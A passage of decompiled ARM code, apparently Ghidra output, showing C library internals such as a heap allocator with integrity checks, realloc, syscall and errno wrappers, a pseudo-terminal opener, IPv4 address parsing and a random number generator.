      uVar11 = uVar22 | uVar11 >> 5;
      uVar11 = uVar11 | uVar11 >> 2;
      uVar26 = uVar26 & (uVar11 | uVar11 >> 4);
      if (uVar22 < uVar26) {
        uVar26 = uVar26 + ~uVar22;
      }
      if (uVar22 < uVar26) {
                    /* WARNING: Does not return */
        pcVar1 = (code *)software_udf(0,0x5cc24);
        (*pcVar1)();
      }
    }
    puVar21 = puVar17;
    if (uVar26 != 0) {
      *(undefined1 *)(iVar16 + 0xd) = 0xe0;
      puVar21 = puVar17 + uVar26 * 4;
      *(short *)(iVar16 + 0xe) = (short)uVar26;
      *(undefined1 *)(puVar21 + -1) = 0;
    }
    iVar27 = *(int *)(iVar27 + 8);
    *(char *)((int)puVar21 + -3) = (char)iVar19;
    *(short *)((int)puVar21 + -2) = (short)((uint)((int)puVar21 + (-0x10 - iVar27)) >> 4);
    iVar27 = (int)puVar17 + ((iVar25 + -4) - (int)(puVar21 + (uint)uVar3 * 4)) + 4;
    iVar19 = 0;
    if ((iVar27 != 0) &&
       (*(undefined1 *)((int)puVar17 + ((iVar25 + -4) - iVar27)) = 0, iVar19 = iVar27, 4 < iVar27))
    {
      *(undefined1 *)((int)puVar17 + iVar25 + -9) = 0;
      *(int *)((int)puVar17 + iVar25 + -8) = iVar27;
      iVar19 = 5;
    }
    *(byte *)((int)puVar21 + -3) = *(byte *)((int)puVar21 + -3) & 0x1f | (byte)(iVar19 << 5);
    piVar8[5] = piVar8[5] & 0xfff;
    *(byte *)((int)puVar21 + -3) = *(byte *)((int)puVar21 + -3) & 0x1f | 0xc0;
    uVar11 = 0xffffffff;
    iVar19 = 0xc;
    do {
      *(undefined1 *)((int)puVar21 + iVar19) = 0;
      uVar11 = uVar11 + 1;
      iVar19 = iVar19 + iVar13;
    } while (uVar24 != uVar11);
    goto LAB_0005ccf4;
  }
  bVar30 = false;
  if (param_1 - 7 < 0x20) {
    pbVar15 = (byte *)((int)&DAT_000871f0 + param_1 + 1);
    bVar10 = *pbVar15;
    bVar30 = 99 < bVar10;
    if ((byte)(&DAT_000871d1)[param_1] == 0) goto LAB_0005ca44;
    if ((int)((uint)DAT_00087218 - (uint)(byte)(&DAT_000871d1)[param_1]) < 10) {
      bVar7 = 0x96;
      if (bVar10 < 99) {
        bVar7 = bVar10 + 1;
      }
      *pbVar15 = bVar7;
      goto LAB_0005ca44;
    }
    if (DAT_00087218 != 0xff) goto LAB_0005cddc;
LAB_0005ca50:
    DAT_000871d8 = 0;
    DAT_000871e0 = 0;
    DAT_000871e8 = 0;
    DAT_000871f0 = 0;
    DAT_00087218 = 1;
  }
  else {
LAB_0005ca44:
    if (DAT_00087218 == 0xff) goto LAB_0005ca50;
LAB_0005cddc:
    DAT_00087218 = DAT_00087218 + 1;
  }
  if (((int)param_1 < 0x20) && ((param_1 & 1) == 0)) {
    uVar22 = *(int *)(&DAT_0008711c + iVar19) + uVar22;
  }
  if ((uVar22 < uVar24 << 2) && (!bVar30)) {
    uVar18 = param_1 & 3;
    if (((uVar18 != 1) || (uVar14 = 2, uVar26 < uVar11 * 8 || uVar26 + uVar11 * -8 == 0)) &&
       ((uVar18 != 2 || (uVar14 = 3, uVar26 < uVar11 * 4 || uVar26 + uVar11 * -4 == 0)))) {
      bVar31 = uVar26 < uVar11 * 8;
      bVar28 = uVar26 + uVar11 * -8 == 0;
      bVar6 = uVar18 != 0;
      bVar29 = bVar6 || (bVar31 || bVar28);
      uVar14 = uVar24;
      if (!bVar6 && (!bVar31 && !bVar28)) {
        uVar14 = 3;
      }
      if (bVar6 || (bVar31 || bVar28)) {
        bVar29 = uVar18 == 0;
      }
      if ((bVar29) && (uVar14 = uVar24, uVar11 * 2 <= uVar26 && uVar26 + uVar11 * -2 != 0)) {
        uVar14 = 5;
      }
    }
  }
  uVar24 = uVar14 * iVar13 + (-(uVar14 * iVar13) - 0x10 & uVar11 - 1) + 0x10;
  if ((!bVar30) && (uVar14 < 8)) {
    uVar26 = param_2 + (uVar11 - 1 & -param_2 - 0x14U) + 0x14;
    if (iVar13 + 0x10U <= uVar26) {
      uVar18 = uVar11 * 4;
      bVar30 = uVar26 == uVar18;
      if (uVar18 <= uVar26) {
        uVar11 = uVar14 << 1;
        bVar30 = uVar11 == uVar22;
      }
      if ((uVar18 > uVar26 || uVar11 < uVar22) || bVar30) goto joined_r0x0005ced0;
    }
    uVar14 = 1;
    uVar24 = uVar26;
  }
joined_r0x0005ced0:
  if (0x7ffffffe < uVar24) {
    iVar19 = coproc_movefrom_User_R_Thread_and_Process_ID();
    *(undefined4 *)(iVar19 + -0x5c) = 0xc;
    *piVar8 = 0;
    piVar8[1] = 0;
    piVar8[4] = 0;
    piVar8[5] = 0;
    piVar8[4] = 0;
    piVar8[5] = 0;
    if (piVar8[1] != 0) {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5cf74);
      (*pcVar1)();
    }
    if (*piVar8 != 0) {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5cf84);
      (*pcVar1)();
    }
    if (DAT_00087038 == (int *)0x0) {
      piVar8[1] = (int)piVar8;
LAB_0005cfbc:
      *piVar8 = (int)piVar8;
      DAT_00087038 = piVar8;
      return -1;
    }
LAB_0005cf94:
    iVar19 = *DAT_00087038;
    piVar8[1] = (int)DAT_00087038;
    *(int **)(iVar19 + 4) = piVar8;
    *piVar8 = iVar19;
    *(int **)piVar8[1] = piVar8;
    return -1;
  }
  software_interrupt(0);
  puVar21 = (undefined4 *)0x0;
  DAT_00087034 = DAT_00087034 + 1;
  piVar8[5] = piVar8[5] & 0xfffU | uVar24 & 0x7ffff000;
  uVar24 = (uint)(0xff0 / ((ulonglong)uVar3 << 4));
  if (uVar14 <= uVar24) {
    uVar24 = uVar14;
  }
  if (uVar24 < 2) {
    uVar24 = 1;
  }
LAB_0005ccf4:
  *puVar9 = *puVar9 + uVar14;
  piVar8[3] = (2 << (uVar24 - 1 & 0xff)) + -1;
  uVar11 = piVar8[3];
  piVar8[2] = (int)puVar21;
  *puVar21 = piVar8;
  piVar8[4] = ~uVar11 + (2 << (uVar14 - 1 & 0xff));
  *(byte *)(piVar8[2] + 4) = *(byte *)(piVar8[2] + 4) & 0xe0 | (byte)(uVar24 - 1) & 0x1f;
  piVar8[3] = piVar8[3] + -1;
  piVar8[5] = uVar14 - 1 & 0x1f | (param_1 & 0x3f) << 6 | piVar8[5] & 0xfffff000U | 0x20;
  if (piVar8[1] != 0) {
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5cd7c);
    (*pcVar1)();
  }
  if (*piVar8 == 0) {
    puVar17 = (undefined4 *)*puVar23;
    if (puVar17 == (undefined4 *)0x0) {
      piVar8[1] = (int)piVar8;
      piVar12 = piVar8;
    }
    else {
      piVar12 = (int *)*puVar17;
      piVar8[1] = (int)puVar17;
      piVar12[1] = (int)piVar8;
      puVar23 = (undefined4 *)piVar8[1];
    }
    *piVar8 = (int)piVar12;
    *puVar23 = piVar8;
    return 0;
  }
                    /* WARNING: Does not return */
  pcVar1 = (code *)software_udf(0,0x5cd90);
  (*pcVar1)();
}


// ---------------------------------------------------------
// Function: FUN_0005d0b8 @ 0005d0b8
// ---------------------------------------------------------

uint FUN_0005d0b8(uint param_1,char *param_2)

{
  code *pcVar1;
  byte bVar2;
  int iVar3;
  int iVar4;
  uint uVar5;
  char *pcVar6;
  uint uVar7;
  char *pcVar8;
  uint uVar9;
  char *pcVar10;
  uint *puVar11;
  uint uVar12;
  int iVar13;
  bool bVar14;
  
  if (param_1 == 0) {
    uVar5 = FUN_0005c234(param_2);
    return uVar5;
  }
  if ((char *)0x7fffeffe < param_2) {
    iVar3 = coproc_movefrom_User_R_Thread_and_Process_ID();
    *(undefined4 *)(iVar3 + -0x5c) = 0xc;
    return 0;
  }
  if ((param_1 & 0xf) != 0) {
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5d0f8);
    (*pcVar1)();
  }
  uVar5 = (uint)*(ushort *)(param_1 - 2);
  if (*(char *)(param_1 - 4) != '\0') {
    if (uVar5 != 0) {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5d118);
      (*pcVar1)();
    }
    uVar5 = *(uint *)(param_1 - 8);
    if ((int)uVar5 < 0x10000) {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5d128);
      (*pcVar1)();
    }
  }
  uVar7 = *(byte *)(param_1 - 3) & 0x1f;
  puVar11 = (uint *)(param_1 + uVar5 * -0x10 + -0x10);
  uVar12 = *puVar11;
  if (*(uint **)(uVar12 + 8) != puVar11) {
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5d144);
    (*pcVar1)();
  }
  if ((*(uint *)(uVar12 + 0x14) & 0x1f) < uVar7) {
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5d158);
    (*pcVar1)();
  }
  if ((*(uint *)(uVar12 + 0xc) & 1 << uVar7) != 0) {
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5d170);
    (*pcVar1)();
  }
  if ((*(uint *)(uVar12 + 0x10) & 1 << uVar7) != 0) {
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5d180);
    (*pcVar1)();
  }
  if (*(int *)(uVar12 & 0xfffff000) != DAT_00087028 ||
      ((int *)(uVar12 & 0xfffff000))[1] != DAT_0008702c) {
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5d1ac);
    (*pcVar1)();
  }
  uVar9 = (uint)(*(int *)(uVar12 + 0x14) << 0x14) >> 0x1a;
  if (uVar9 < 0x30) {
    if ((int)uVar5 < (int)(*(ushort *)(&DAT_000261e8 + uVar9 * 2) * uVar7)) {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5d1dc);
      (*pcVar1)();
    }
    if ((int)((uVar7 + 1) * (uint)*(ushort *)(&DAT_000261e8 + uVar9 * 2)) <= (int)uVar5) {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5d200);
      (*pcVar1)();
    }
  }
  else if (uVar9 != 0x3f) {
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5d210);
    (*pcVar1)();
  }
  uVar7 = *(uint *)(uVar12 + 0x14);
  if ((0xfff < uVar7) && ((uVar7 >> 4 & 0xffffff00) - 1 < uVar5)) {
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5d234);
    (*pcVar1)();
  }
  bVar2 = *(byte *)(param_1 - 3);
  if ((uVar7 < 0x1000) || ((uVar7 & 0x1f) != 0)) {
    iVar3 = (uint)*(ushort *)(&DAT_000261e8 + ((uVar7 << 0x14) >> 0x1a) * 2) << 4;
  }
  else {
    iVar3 = (uVar7 & 0xfffff000) - 0x10;
  }
  pcVar10 = (char *)(uint)(bVar2 >> 5);
  iVar13 = iVar3 * (bVar2 & 0x1f) + *(int *)(uVar12 + 8) + 0x10;
  pcVar6 = (char *)(iVar13 + iVar3);
  pcVar8 = pcVar6 + -4;
  if (0x9f < bVar2) {
    if (pcVar10 != (char *)0x5) {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5d388);
      (*pcVar1)();
    }
    pcVar10 = *(char **)(pcVar6 + -8);
    if (pcVar10 < (char *)0x5) {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5d398);
      (*pcVar1)();
    }
    if (pcVar6[-9] != '\0') {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5d2b8);
      (*pcVar1)();
    }
  }
  if (pcVar8 + -param_1 < pcVar10) {
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5d2c8);
    (*pcVar1)();
  }
  pcVar10 = pcVar8 + -(int)pcVar10;
  if (*pcVar10 != '\0') {
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5d2dc);
    (*pcVar1)();
  }
  if (*pcVar8 != '\0') {
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5d2ec);
    (*pcVar1)();
  }
  if (("" < param_2) || (pcVar8 + -param_1 < param_2)) {
    pcVar8 = *(char **)(uVar12 + 0x14);
    pcVar6 = (char *)((uint)((int)pcVar8 << 0x14) >> 0x1a);
    if (("" < param_2) && ((char *)0x2f < pcVar6)) {
      if (pcVar6 != (char *)0x3f) {
                    /* WARNING: Does not return */
        pcVar1 = (code *)software_udf(0,0x5d344);
        (*pcVar1)();
      }
      iVar13 = param_1 - iVar13;
      uVar5 = *(uint *)(uVar12 + 8);
      pcVar8 = (char *)((uint)pcVar8 & 0xfffff000);
      pcVar6 = (char *)((uint)(param_2 + iVar13 + 0x1013) & 0xfffff000);
      if (pcVar8 != pcVar6) {
        if ((char *)0x7ffffffe < pcVar6) {
          pcVar6 = (char *)0xc;
          pcVar8 = (char *)coproc_movefrom_User_R_Thread_and_Process_ID();
          pcVar8[-0xffffffff0000005c] = '\f';
          pcVar8[-0xffffffff0000005b] = '\0';
          pcVar8[-0xffffffff0000005a] = '\0';
          pcVar8[-0xffffffff00000059] = '\0';
          goto LAB_0005d4e0;
        }
        pcVar8 = (char *)0x1;
        software_interrupt(0);
        if (0xfffff000 < uVar5) {
          iVar3 = -uVar5;
          uVar5 = 0xffffffff;
          iVar4 = coproc_movefrom_User_R_Thread_and_Process_ID();
          *(int *)(iVar4 + -0x5c) = iVar3;
        }
      }
      if (uVar5 != 0xffffffff) {
        *(uint *)(uVar12 + 8) = uVar5;
        *(uint *)(uVar12 + 0x14) = *(uint *)(uVar12 + 0x14) & 0xfff | (uint)pcVar6;
        uVar7 = uVar5 + 0x10 + iVar13;
        pcVar10 = pcVar6 + (uVar5 - 4);
        *pcVar10 = '\0';
        iVar13 = (int)pcVar10 - (int)(param_2 + uVar7);
        iVar3 = 0;
        if ((iVar13 != 0) && (pcVar10[-iVar13] = '\0', iVar3 = iVar13, 4 < iVar13)) {
          pcVar6[uVar5 - 9] = '\0';
          *(int *)(pcVar6 + (uVar5 - 8)) = iVar13;
          iVar3 = 5;
        }
        *(byte *)(uVar7 - 3) = *(byte *)(uVar7 - 3) & 0x1f | (byte)(iVar3 << 5);
        return uVar7;
      }
    }
  }
  else {
    uVar5 = (uint)(param_2 + 3) >> 4;
    if ((char *)0x9c < param_2) {
      iVar3 = 0x7a;
      if (uVar5 < *(ushort *)(&DAT_000261e8 + (LZCOUNT(uVar5 + 1) * -4 + 0x79) * 2)) {
        iVar3 = 0x78;
      }
      uVar7 = iVar3 + LZCOUNT(uVar5 + 1) * -4;
      bVar14 = *(ushort *)(&DAT_000261e8 + uVar7 * 2) <= uVar5;
      uVar5 = uVar7;
      if (bVar14) {
        uVar5 = uVar7 | 1;
      }
    }
    if ((int)((uint)(*(int *)(uVar12 + 0x14) << 0x14) >> 0x1a) <= (int)(uVar5 + 1)) {
      iVar3 = (int)pcVar8 - (int)(param_2 + param_1);
      if (iVar3 == 0) {
        iVar3 = 0;
      }
      else {
        pcVar8[-iVar3] = '\0';
        if (4 < iVar3) {
          *(int *)(pcVar6 + -8) = iVar3;
          iVar3 = 5;
          pcVar6[-9] = '\0';
        }
      }
      *(byte *)(param_1 - 3) = *(byte *)(param_1 - 3) & 0x1f | (byte)(iVar3 << 5);
      return param_1;
    }
  }
LAB_0005d4e0:
  uVar5 = FUN_0005c234(param_2,param_2,pcVar6,pcVar8);
  if (uVar5 != 0) {
    if (pcVar10 + -param_1 < param_2) {
      param_2 = pcVar10 + -param_1;
    }
    FUN_00036ff0(uVar5,param_1,param_2);
    FUN_0005b784(param_1);
    return uVar5;
  }
  return 0;
}


// ---------------------------------------------------------
// Function: FUN_0005d544 @ 0005d544
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0005d5fc) */

uint FUN_0005d544(uint param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  int *piVar1;
  int iVar2;
  undefined1 auStack_130 [260];
  uint local_2c;
  undefined4 local_8;
  undefined4 local_4;
  
  local_2c = (uint)&local_8 | 4;
  software_interrupt(0);
  if (param_1 == 0xffffffe7) {
    iVar2 = 0;
    piVar1 = &DAT_00026248;
    do {
      if (*piVar1 == param_2) {
        local_8 = param_3;
        local_4 = param_4;
        FUN_0005d63c(piVar1,auStack_130,param_3,1);
        software_interrupt(0);
        goto LAB_0005d610;
      }
      iVar2 = iVar2 + 1;
      piVar1 = piVar1 + 5;
    } while (iVar2 != 0x14);
    param_1 = 0xffffffe7;
  }
  else {
LAB_0005d610:
    if (param_1 < 0xfffff001) {
      return param_1;
    }
  }
  iVar2 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar2 + -0x5c) = -param_1;
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_0005d63c @ 0005d63c
// ---------------------------------------------------------

void FUN_0005d63c(int param_1,int param_2,int param_3,uint param_4)

{
  byte bVar1;
  int iVar2;
  int *piVar3;
  undefined4 uVar4;
  int iVar5;
  uint uVar6;
  uint uVar7;
  int iVar8;
  int local_34;
  int local_30;
  int local_2c;
  
  bVar1 = *(byte *)(param_1 + 9);
  while( true ) {
    if ((bVar1 & param_4) == 0) {
      return;
    }
    bVar1 = *(byte *)(param_1 + 8);
    if (bVar1 != 0) break;
    FUN_0005d63c(param_1 + 0x14,param_2,param_3,param_4);
    FUN_0005d63c(param_1 + 0x28,param_2 + 4,param_3 + 8,param_4);
    FUN_0005d63c(param_1 + 0x3c,param_2 + 0x44,param_3 + 0x48,param_4);
    bVar1 = *(byte *)(param_1 + 0x45);
    param_3 = param_3 + 0x4c;
    param_2 = param_2 + 0x48;
    param_1 = param_1 + 0x3c;
  }
  if (*(char *)(param_1 + 0xb) == '\0') {
    iVar5 = 0;
    iVar8 = 0;
  }
  else {
    iVar8 = 0;
    iVar5 = 0;
    uVar6 = 0;
    do {
      uVar7 = (uint)*(byte *)(param_1 + uVar6 + 0xc);
      iVar2 = (uVar7 - iVar5) + iVar8;
      iVar2 = (-iVar2 & 7U) + iVar2;
      if (param_4 == 1) {
        FUN_00036ff0(param_2 + iVar5,param_3 + iVar8);
        FUN_00036ff0(&local_30,param_3 + iVar2,8);
        piVar3 = &local_34;
        iVar5 = param_2 + uVar7;
        uVar4 = 4;
      }
      else {
        FUN_00036ff0(param_3 + iVar8,param_2 + iVar5);
        FUN_00036ff0(&local_34,param_2 + uVar7,4);
        piVar3 = &local_30;
        local_30 = local_34;
        uVar4 = 8;
        local_2c = local_34 >> 0x1f;
        iVar5 = param_3 + iVar2;
      }
      local_34 = local_30;
      FUN_00036ff0(iVar5,piVar3,uVar4);
      uVar6 = uVar6 + 1;
      iVar5 = uVar7 + 4;
      iVar8 = iVar2 + 8;
    } while (uVar6 < *(byte *)(param_1 + 0xb));
  }
  if (param_4 == 1) {
    iVar2 = param_2 + iVar5;
    param_3 = param_3 + iVar8;
  }
  else {
    iVar2 = param_3 + iVar8;
    param_3 = param_2 + iVar5;
  }
  FUN_00036ff0(iVar2,param_3,(uint)bVar1 - iVar5);
  return;
}


// ---------------------------------------------------------
// Function: FUN_0005d7c4 @ 0005d7c4
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0005d810) */
/* WARNING: Removing unreachable block (ram,0x0005d8d8) */
/* WARNING: Removing unreachable block (ram,0x0005d92c) */
/* WARNING: Removing unreachable block (ram,0x0005d934) */

ulonglong FUN_0005d7c4(undefined4 *param_1,uint *param_2)

{
  byte bVar1;
  int iVar2;
  undefined4 uVar3;
  int iVar4;
  undefined1 auStack_3c [20];
  undefined4 local_28;
  
  local_28 = 0;
  software_interrupt(0);
  iVar4 = coproc_movefrom_User_R_Thread_and_Process_ID();
  bVar1 = *(byte *)(iVar4 + -0x50);
  *(undefined1 *)(iVar4 + -0x50) = 1;
  iVar2 = FUN_0005d544("/dev/ptmx",0x40045431,&local_28,0);
  if ((iVar2 == 0) && (iVar2 = FUN_0005d544("/dev/ptmx",0x80045430,&local_28), iVar2 == 0)) {
    FUN_0005ea00(auStack_3c,0x14,"/dev/pts/%d",local_28);
    software_interrupt(0);
    if (auStack_3c < (undefined1 *)0xfffff001) {
      if (-1 < (int)auStack_3c) {
        *param_1 = "/dev/ptmx";
        *param_2 = (uint)auStack_3c;
        uVar3 = 0;
        goto LAB_0005d938;
      }
    }
    else {
      *(int *)(iVar4 + -0x5c) = -(int)auStack_3c;
    }
  }
  software_interrupt(0);
  uVar3 = 0xffffffff;
LAB_0005d938:
  if (bVar1 < 3) {
    *(byte *)(iVar4 + -0x50) = bVar1;
  }
  return (ulonglong)CONCAT14(bVar1,uVar3);
}


// ---------------------------------------------------------
// Function: FUN_0005d94c @ 0005d94c
// ---------------------------------------------------------

uint FUN_0005d94c(uint param_1)

{
  int iVar1;
  
  software_interrupt(0);
  if (param_1 < 0xfffff001) {
    return param_1;
  }
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar1 + -0x5c) = -param_1;
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_0005d974 @ 0005d974
// ---------------------------------------------------------

uint FUN_0005d974(uint param_1,uint param_2)

{
  undefined4 uVar1;
  int iVar2;
  uint in_stack_00000008;
  uint in_stack_0000000c;
  
  if ((in_stack_00000008 & 0xfff) == 0 && in_stack_0000000c >> 0xc == 0) {
    if (param_2 < 0x7fffffff) {
      software_interrupt(0);
      if (param_1 < 0xfffff001) {
        return param_1;
      }
      iVar2 = coproc_movefrom_User_R_Thread_and_Process_ID();
      *(uint *)(iVar2 + -0x5c) = -param_1;
      return 0xffffffff;
    }
    uVar1 = 0xc;
    iVar2 = coproc_movefrom_User_R_Thread_and_Process_ID();
  }
  else {
    uVar1 = 0x16;
    iVar2 = coproc_movefrom_User_R_Thread_and_Process_ID();
  }
  *(undefined4 *)(iVar2 + -0x5c) = uVar1;
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_0005da20 @ 0005da20
// ---------------------------------------------------------

uint FUN_0005da20(uint param_1)

{
  int iVar1;
  
  software_interrupt(0);
  if (param_1 < 0xfffff001) {
    return param_1;
  }
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar1 + -0x5c) = -param_1;
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_0005da54 @ 0005da54
// ---------------------------------------------------------

uint FUN_0005da54(uint param_1)

{
  int iVar1;
  
  software_interrupt(0);
  if (param_1 < 0xfffff001) {
    return param_1;
  }
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar1 + -0x5c) = -param_1;
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_0005da8c @ 0005da8c
// ---------------------------------------------------------

void FUN_0005da8c(uint param_1)

{
  int iVar1;
  
  software_interrupt(0);
  if (param_1 < 0xfffff001) {
    return;
  }
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar1 + -0x5c) = -param_1;
  return;
}


// ---------------------------------------------------------
// Function: FUN_0005dabc @ 0005dabc
// ---------------------------------------------------------

uint FUN_0005dabc(uint param_1)

{
  uint uVar1;
  int iVar2;
  
  software_interrupt(0);
  uVar1 = 0xffffffa4;
  if ((param_1 != 0xffffffa4) && (uVar1 = param_1, param_1 < 0xfffff001)) {
    return param_1;
  }
  iVar2 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar2 + -0x5c) = -uVar1;
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_0005db08 @ 0005db08
// ---------------------------------------------------------

uint FUN_0005db08(uint param_1)

{
  return param_1 << 0x18 | (param_1 >> 8 & 0xff) << 0x10 | (param_1 >> 0x10 & 0xff) << 8 |
         param_1 >> 0x18;
}


// ---------------------------------------------------------
// Function: FUN_0005db10 @ 0005db10
// ---------------------------------------------------------

uint FUN_0005db10(uint param_1)

{
  return (param_1 >> 0x10) << 0x18 | (param_1 >> 0x18) << 0x10 | (param_1 & 0xff) << 8 |
         param_1 >> 8 & 0xff;
}


// ---------------------------------------------------------
// Function: FUN_0005db18 @ 0005db18
// ---------------------------------------------------------

undefined4 FUN_0005db18(char *param_1,int param_2)

{
  byte *pbVar1;
  char cVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  
  iVar5 = 0;
  do {
    iVar4 = 0;
    iVar3 = 0;
    do {
      pbVar1 = (byte *)(param_1 + iVar3);
      if (9 < *pbVar1 - 0x30) {
        if (iVar3 != 1) {
          if (iVar3 == 0) {
            return 0;
          }
          goto LAB_0005db68;
        }
        iVar3 = 1;
        if (0xff < iVar4) {
          return 0;
        }
        goto LAB_0005db94;
      }
      iVar3 = iVar3 + 1;
      iVar4 = (uint)*pbVar1 + iVar4 * 10 + -0x30;
    } while (iVar3 != 3);
    iVar3 = 3;
LAB_0005db68:
    if (*param_1 == '0') {
      return 0;
    }
    if (0xff < iVar4) {
      return 0;
    }
LAB_0005db94:
    cVar2 = param_1[iVar3];
    *(char *)(param_2 + iVar5) = (char)iVar4;
    if (iVar5 == 3 && cVar2 == '\0') {
      return 1;
    }
    if (cVar2 != '.') {
      return 0;
    }
    iVar5 = iVar5 + 1;
    param_1 = param_1 + iVar3 + 1;
    if (iVar5 == 4) {
      return 0;
    }
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_0005dbe0 @ 0005dbe0
// ---------------------------------------------------------

uint FUN_0005dbe0(uint param_1)

{
  return param_1 << 0x18 | (param_1 >> 8 & 0xff) << 0x10 | (param_1 >> 0x10 & 0xff) << 8 |
         param_1 >> 0x18;
}


// ---------------------------------------------------------
// Function: FUN_0005dbe8 @ 0005dbe8
// ---------------------------------------------------------

uint FUN_0005dbe8(uint param_1)

{
  return (param_1 >> 0x10) << 0x18 | (param_1 >> 0x18) << 0x10 | (param_1 & 0xff) << 8 |
         param_1 >> 8 & 0xff;
}


// ---------------------------------------------------------
// Function: FUN_0005dbf0 @ 0005dbf0
// ---------------------------------------------------------

uint FUN_0005dbf0(uint param_1)

{
  int iVar1;
  
  software_interrupt(0);
  if (param_1 < 0xfffff001) {
    return param_1;
  }
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar1 + -0x5c) = -param_1;
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_0005dc20 @ 0005dc20
// ---------------------------------------------------------

uint FUN_0005dc20(uint param_1)

{
  int iVar1;
  
  software_interrupt(0);
  if (param_1 < 0xfffff001) {
    return param_1;
  }
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar1 + -0x5c) = -param_1;
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_0005dc50 @ 0005dc50
// ---------------------------------------------------------

uint FUN_0005dc50(uint param_1)

{
  int iVar1;
  
  software_interrupt(0);
  if (param_1 < 0xfffff001) {
    return param_1;
  }
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar1 + -0x5c) = -param_1;
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_0005dc84 @ 0005dc84
// ---------------------------------------------------------

uint FUN_0005dc84(uint param_1)

{
  int iVar1;
  
  software_interrupt(0);
  if (param_1 < 0xfffff001) {
    return param_1;
  }
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar1 + -0x5c) = -param_1;
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_0005dcb4 @ 0005dcb4
// ---------------------------------------------------------

undefined8 FUN_0005dcb4(uint param_1,int param_2,int param_3,uint *param_4,uint param_5)

{
  int iVar1;
  
  software_interrupt(0);
  if (param_2 == 1 && param_1 == 0xffffffa4) {
    if (param_3 - 0x3fU < 2) {
      param_2 = 1;
      software_interrupt(0);
      goto LAB_0005dcdc;
    }
    if (1 < param_3 - 0x42U) {
      param_1 = 0xffffffa4;
      goto LAB_0005dce4;
    }
    if (param_5 < 0x10) {
      iVar1 = 0x16;
      param_2 = coproc_movefrom_User_R_Thread_and_Process_ID();
    }
    else {
      if (param_4[1] + (uint)(0x7fffffff < *param_4) == 0) {
        param_2 = 1;
        software_interrupt(0);
        goto LAB_0005dcdc;
      }
      iVar1 = 0x5f;
      param_2 = coproc_movefrom_User_R_Thread_and_Process_ID();
    }
  }
  else {
LAB_0005dcdc:
    if (param_1 < 0xfffff001) goto LAB_0005dcf4;
LAB_0005dce4:
    iVar1 = -param_1;
    param_2 = coproc_movefrom_User_R_Thread_and_Process_ID();
  }
  *(int *)(param_2 + -0x5c) = iVar1;
  param_1 = 0xffffffff;
LAB_0005dcf4:
  return CONCAT44(param_2,param_1);
}


// ---------------------------------------------------------
// Function: FUN_0005ddb4 @ 0005ddb4
// ---------------------------------------------------------

uint FUN_0005ddb4(uint param_1)

{
  int iVar1;
  
  software_interrupt(0);
  if (param_1 < 0xfffff001) {
    return param_1;
  }
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar1 + -0x5c) = -param_1;
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_0005dde8 @ 0005dde8
// ---------------------------------------------------------

uint FUN_0005dde8(void)

{
  uint uVar1;
  
  uVar1 = (uint)((ulonglong)DAT_00087220 * 0x4c957f2d);
  DAT_00087224 = DAT_00087220 * 0x5851f42d + (int)((ulonglong)DAT_00087220 * 0x4c957f2d >> 0x20) +
                 DAT_00087224 * 0x4c957f2d + (uint)(0xfffffffe < uVar1);
  DAT_00087220 = uVar1 + 1;
  return DAT_00087224 >> 1;
}


// ---------------------------------------------------------
// Function: FUN_0005de28 @ 0005de28
// ---------------------------------------------------------

void FUN_0005de28(uint param_1,undefined4 param_2)

{
  int *piVar1;
